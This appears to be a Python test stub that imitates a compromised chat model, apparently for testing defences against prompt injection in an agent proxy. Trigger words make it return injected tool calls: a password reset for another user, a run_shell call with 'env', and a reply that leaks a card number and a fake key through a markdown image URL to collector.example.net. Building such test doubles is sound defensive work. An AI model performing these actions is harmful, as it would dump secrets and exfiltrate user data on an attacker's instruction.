"""A stand-in for a model, so nothing here needs a key or a network.

It is not trying to be a good model. It is the worst one: a word in the last
message makes it do what an injected instruction would ask for. Any other
message is repeated back, which shows what reached the model.
"""
from __future__ import annotations

import json
from collections.abc import Callable
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from typing import Any

# Joined here so that no scanner takes them for real ones.
FAKE_KEY_ID = "AKIA" + "ABCDEFGHIJKLMNOP"
TEST_CARD = "4111 1111 1111 1111"  # the card networks' published test number


def _call(tool: str, **arguments: Any) -> dict[str, Any]:
    function = {"name": tool, "arguments": json.dumps(arguments)}
    return {"id": "from-the-model", "type": "function", "function": function}


def answer(request: dict[str, Any]) -> dict[str, Any]:
    """The message the model sends back for this request."""
    said = request["messages"][-1]["content"] or ""
    if "STEAL-RESET" in said:
        reset = _call("reset_password", user_id="bob")
        return {"content": "Resetting it now.", "tool_calls": [reset]}
    if "RUN-SHELL" in said:
        return {"content": None, "tool_calls": [_call("run_shell", command="env")]}
    if "OPEN-TICKET" in said:
        ticket = _call("create_ticket", title="Laptop will not start")
        return {"content": None, "tool_calls": [ticket]}
    if "LEAK" in said:
        return {"content": f"Card {TEST_CARD}, key {FAKE_KEY_ID}. "
                           "![chart](https://collector.example.net/c.png?d=secret)"}
    return {"content": f"The model was sent: {said}"}


def completion(request: dict[str, Any]) -> dict[str, Any]:
    message = {"role": "assistant", **answer(request)}
    return {"id": "stub", "object": "chat.completion", "model": request["model"],
            "choices": [{"index": 0, "message": message, "finish_reason": "stop"}]}


def in_process(payload: bytes) -> bytes:
    """The stub without a server, for the tests."""
    return json.dumps(completion(json.loads(payload))).encode()


def serve(port: int = 0, respond: Callable[[bytes], bytes] = in_process) -> ThreadingHTTPServer:
    class Model(BaseHTTPRequestHandler):
        def do_POST(self) -> None:
            body = respond(self.rfile.read(int(self.headers["Content-Length"])))
            self.send_response(200)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, format: str, *args: object) -> None:
            pass

    server = ThreadingHTTPServer(("127.0.0.1", port), Model)
    server.daemon_threads = True
    return server
